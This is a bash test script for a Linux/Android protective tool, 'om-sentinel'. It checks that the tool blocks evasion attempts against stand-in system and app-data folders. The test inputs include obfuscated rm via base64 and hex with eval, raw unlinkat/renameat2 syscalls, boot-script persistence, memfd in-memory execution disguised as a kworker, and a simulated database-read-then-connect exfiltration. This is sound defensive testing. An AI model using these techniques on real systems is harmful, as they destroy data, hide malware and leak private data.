#!/usr/bin/env bash
# DFRoot / Dead Man against the ways a script or a program could get around them, on Linux: a
# folder plays /system (--test-system), another plays /data/data (--test-app-data), and the
# user's folder plays /data/local/tmp, where everything must keep working.
#   tools/evasion-tests.sh [path/to/om-sentinel]      (bind mount cases need sudo -n)
set -u
here=$(cd "$(dirname "$0")" && pwd)
bin=$(cd "$here/.." && pwd)/target/release/om-sentinel
bin=${1:-$bin}
work=$(mktemp -d /tmp/om_ev.XXXXXX)
cleanup() {
    if [ -n "${bound:-}" ]; then sudo -n umount "$bound" 2>/dev/null; fi
    case "$work" in /tmp/om_ev.*) rm -rf -- "$work" ;; esac
}
trap cleanup EXIT
SYS=$work/system; APPS=$work/data/data; TMPD=$work/local_tmp
pass=0; fails=0
ok() { echo "PASS  $*"; pass=$((pass + 1)); }
bad() { echo "FAIL  $*"; fails=$((fails + 1)); }
reset() {
    rm -rf -- "$SYS" "$APPS" "$TMPD" "$work/link" "$work/log" "$work/err"
    mkdir -p "$SYS/bin" "$SYS/etc/init" "$APPS/com.chat/databases" "$APPS/com.chat/cache" "$APPS/com.chat/shared_prefs" "$TMPD"
    for f in "$SYS/build.prop" "$SYS/bin/sh" "$SYS/a" "$SYS/b"; do echo keep > "$f"; done
    echo secret > "$APPS/com.chat/databases/msgstore.db"
    echo '<map/>' > "$APPS/com.chat/shared_prefs/p.xml"
    echo tmp > "$APPS/com.chat/cache/c.bin"
}
# mode: --dfroot or --deadman
run() {
    local mode=$1; shift
    (cd "$TMPD" && timeout 20 "$bin" "$mode" --log "$work/log" --test-system "$SYS" --test-app-data "$APPS" \
        --exempt "$TMPD" -- bash -c "$1" >"$work/out" 2>"$work/err")
    echo $? >"$work/rc"
}
kept() { [ "$(cat "$1" 2>/dev/null)" = "${2:-keep}" ]; }
told() { grep -q "$1" "$work/err"; }

for mode in --dfroot --deadman; do
    m=${mode#--}
    # Wiping the OS, however it is written.
    reset; run $mode "cd $SYS/bin && rm -f ../a"; kept "$SYS/a" && ok "$m: relative path ../ refused" || bad "$m: relative rm deleted"
    reset; run $mode "ln -s $SYS $work/link; rm -f $work/link/b"; kept "$SYS/b" && ok "$m: symlink refused" || bad "$m: symlink rm"
    reset; run $mode "/bin/rm -f $SYS//./bin/../a"; kept "$SYS/a" && ok "$m: /bin/rm with // and .. refused" || bad "$m: rm path tricks"
    reset; run $mode "cp /dev/null $SYS/build.prop"; kept "$SYS/build.prop" && ok "$m: cp /dev/null refused" || bad "$m: cp /dev/null emptied it"
    reset; run $mode "truncate -s 0 $SYS/build.prop"; kept "$SYS/build.prop" && ok "$m: truncate refused" || bad "$m: truncate emptied it"
    reset; run $mode ": > $SYS/build.prop"; kept "$SYS/build.prop" && ok "$m: > file refused" || bad "$m: > emptied it"
    told "would delete or change the system" && ok "$m: the terminal says why: $(head -1 "$work/err")" || bad "$m: no reason: $(cat "$work/err")"
    reset; run $mode "dd if=/dev/zero of=$SYS/bin/sh bs=1 count=4 2>/dev/null"; kept "$SYS/bin/sh" && ok "$m: dd refused" || bad "$m: dd wrote"
    reset; run $mode "echo evil > $TMPD/x; mv -f $TMPD/x $SYS/bin/sh"; kept "$SYS/bin/sh" && ok "$m: mv -f over an OS file refused" || bad "$m: mv -f replaced it"
    reset; run $mode "echo 'rm -f $SYS/a' | sh"; kept "$SYS/a" && ok "$m: pipe to sh refused" || bad "$m: pipe to sh"
    reset; run $mode "sh -s <<'E'
rm -f $SYS/a
E"; kept "$SYS/a" && ok "$m: sh -s refused" || bad "$m: sh -s"
    reset; run $mode "eval \"\$(printf '%s' 'cm0gLWYg' | base64 -d)$SYS/a\""; kept "$SYS/a" && ok "$m: base64 + eval refused" || bad "$m: base64 eval"
    reset; run $mode "x=\$(printf '\\x72\\x6d'); ( \$x -f $SYS/a ) & wait"; kept "$SYS/a" && ok "$m: hex + subshell in background refused" || bad "$m: hex subshell"
    reset; run $mode "python3 -c 'import ctypes,os; l=ctypes.CDLL(None); l.syscall(263, -100, b\"$SYS/a\", 0); print(os.path.exists(\"$SYS/a\"))'"
    kept "$SYS/a" && ok "$m: raw unlinkat syscall refused" || bad "$m: raw unlinkat"
    reset; run $mode "python3 -c 'import ctypes; l=ctypes.CDLL(None); l.syscall(316, -100, b\"$TMPD/../system/a\", -100, b\"$TMPD/stolen\", 0)'"
    kept "$SYS/a" && ok "$m: raw renameat2 refused" || bad "$m: raw renameat2"
    reset; run $mode "ln $SYS/build.prop $TMPD/h && : > $TMPD/h"; kept "$SYS/build.prop" && ok "$m: hard link refused" || bad "$m: hard link emptied it"
    told "hard link" && ok "$m: hard link told" || bad "$m: hard link not told: $(cat "$work/err")"
    # Apps' private data: wiping refused, the cache and editing preferences allowed.
    reset; run $mode "rm -rf $APPS/com.chat"; kept "$APPS/com.chat/databases/msgstore.db" secret && ok "$m: rm -rf app data refused" || bad "$m: app data deleted"
    reset; run $mode "cp /dev/null $APPS/com.chat/databases/msgstore.db"; kept "$APPS/com.chat/databases/msgstore.db" secret && ok "$m: emptying an app database refused" || bad "$m: database emptied"
    reset; run $mode "rm -f $APPS/com.chat/cache/c.bin && sed -i 's#<map/>#<map><int name=\"x\" value=\"1\"/></map>#' $APPS/com.chat/shared_prefs/p.xml"
    [ ! -e "$APPS/com.chat/cache/c.bin" ] && grep -q 'value="1"' "$APPS/com.chat/shared_prefs/p.xml" && ok "$m: cache cleared and sed -i on prefs allowed" || bad "$m: cache/prefs blocked: $(cat "$work/err")"
    # Persistence and code from memory.
    reset; run $mode "echo 'echo hi' > $SYS/etc/init/evil.rc"; [ ! -s "$SYS/etc/init/evil.rc" ] && ok "$m: boot script refused" || bad "$m: boot script written"
    reset; run $mode "python3 -c 'import os,shutil; fd=os.memfd_create(\"x\"); os.write(fd, open(\"/bin/true\",\"rb\").read()); os.execv(\"/proc/self/fd/%d\" % fd, [\"kworker\"])'"
    told "code hidden in memory" && ok "$m: memfd exec refused" || bad "$m: memfd exec ran: $(cat "$work/err")"
    reset; run $mode "python3 -c 'import ctypes; l=ctypes.CDLL(None); print(l.prctl(15, b\"[kworker/0:1H]\", 0, 0, 0))'"
    grep -q -- "-1" "$work/out" && told "kernel thread" && ok "$m: kworker name refused" || bad "$m: kworker name: $(cat "$work/out" "$work/err")"
    reset; run $mode "cat $APPS/com.chat/databases/msgstore.db > /dev/null; python3 -c 'import socket; s=socket.socket(); s.settimeout(2); s.connect((\"93.184.216.34\", 443))' 2>&1 | tail -1"
    told "send private data" && ok "$m: exfiltration refused" || bad "$m: exfiltration not refused: $(cat "$work/err")"
    reset; run $mode "( cat $APPS/com.chat/shared_prefs/p.xml > /dev/null; true ); python3 -c 'import socket; s=socket.socket(); s.settimeout(1)
try: s.connect((\"192.0.2.5\", 443))
except OSError: pass'"
    ! told "send private data" && ok "$m: a connection outside the reader's line is not exfiltration" || bad "$m: false positive: $(cat "$work/err")"
    # What must keep working: the temporary folder, reading the OS, exit codes.
    reset; run $mode "echo 1 > $TMPD/f && : > $TMPD/f && truncate -s 0 $TMPD/f && cp /dev/null $TMPD/g && ln $TMPD/g $TMPD/l && cp $TMPD/g $TMPD/h && mv -f $TMPD/h $TMPD/g && rm -rf $TMPD/* && cat $SYS/build.prop >/dev/null && exit 3"
    [ "$(cat "$work/rc")" = 3 ] && [ ! -s "$work/err" ] && ok "$m: /data/local/tmp stand-in works, reads work (rc 3)" || bad "$m: temp folder broken rc=$(cat "$work/rc") $(cat "$work/err")"
done

# Dead Man edits an OS file in place (appending); DFRoot does not.
reset; run --deadman "echo more >> $SYS/build.prop"; [ "$(tail -1 "$SYS/build.prop")" = more ] && ok "deadman: appending to an OS file allowed" || bad "deadman: append refused"
reset; run --dfroot "echo more >> $SYS/build.prop"; kept "$SYS/build.prop" && ok "dfroot: appending to an OS file refused" || bad "dfroot: append allowed"

# Closing the tab hangs up the sentinel: background jobs go with it, nohup ones stay (guarded).
jobs_left() { ps -C sleep -o args= | grep -c "^sleep $1"; }
"$bin" --deadman -- bash -c 'sleep 401 & sleep 402 & nohup sleep 403 >/dev/null 2>&1 & wait' & sp=$!
sleep 1; kill -HUP $sp; sleep 1.5
left=$(( $(jobs_left 401) + $(jobs_left 402) )); kept_nohup=$(jobs_left 403)
[ "$left" = 0 ] && [ "$kept_nohup" = 1 ] && ok "hang-up ends background jobs, nohup survives" || bad "hang-up: $left jobs left, nohup $kept_nohup"
pkill -x -f "sleep 403"; wait $sp 2>/dev/null

# Bind mounts: the OS seen through the temporary folder.
if sudo -n true 2>/dev/null; then
    for mode in --dfroot --deadman; do
        reset; mkdir -p "$TMPD/sys"; sudo -n mount --bind "$SYS" "$TMPD/sys" && bound=$TMPD/sys
        run $mode "rm -f $TMPD/sys/a; : > $TMPD/sys/build.prop"
        sudo -n umount "$TMPD/sys"; bound=
        kept "$SYS/a" && kept "$SYS/build.prop" && told "(= $SYS" && ok "${mode#--}: bind mount alias refused: $(head -1 "$work/err")" ||
            bad "${mode#--}: bind mount: $(cat "$work/err")"
    done
else
    echo "SKIP  bind mounts (no sudo)"
fi

# Speed: the same busy job without and with the sentinel (warm caches first).
find /usr -type f >/dev/null 2>&1
t0=$(date +%s%N); find /usr -type f 2>/dev/null | wc -l >/dev/null; t1=$(date +%s%N)
"$bin" --deadman -- bash -c 'find /usr -type f 2>/dev/null | wc -l >/dev/null'; t2=$(date +%s%N)
t3=$(date +%s%N); for i in $(seq 300); do cat /etc/hostname >/dev/null; done; t4=$(date +%s%N)
"$bin" --deadman -- bash -c 'for i in $(seq 300); do cat /etc/hostname >/dev/null; done'; t5=$(date +%s%N)
echo "speed: find plain $(( (t1-t0)/1000000 )) ms, sentinel $(( (t2-t1)/1000000 )) ms; 300 execs plain $(( (t4-t3)/1000000 )) ms, sentinel $(( (t5-t4)/1000000 )) ms"
echo "pass=$pass fail=$fails"
[ $fails -eq 0 ]
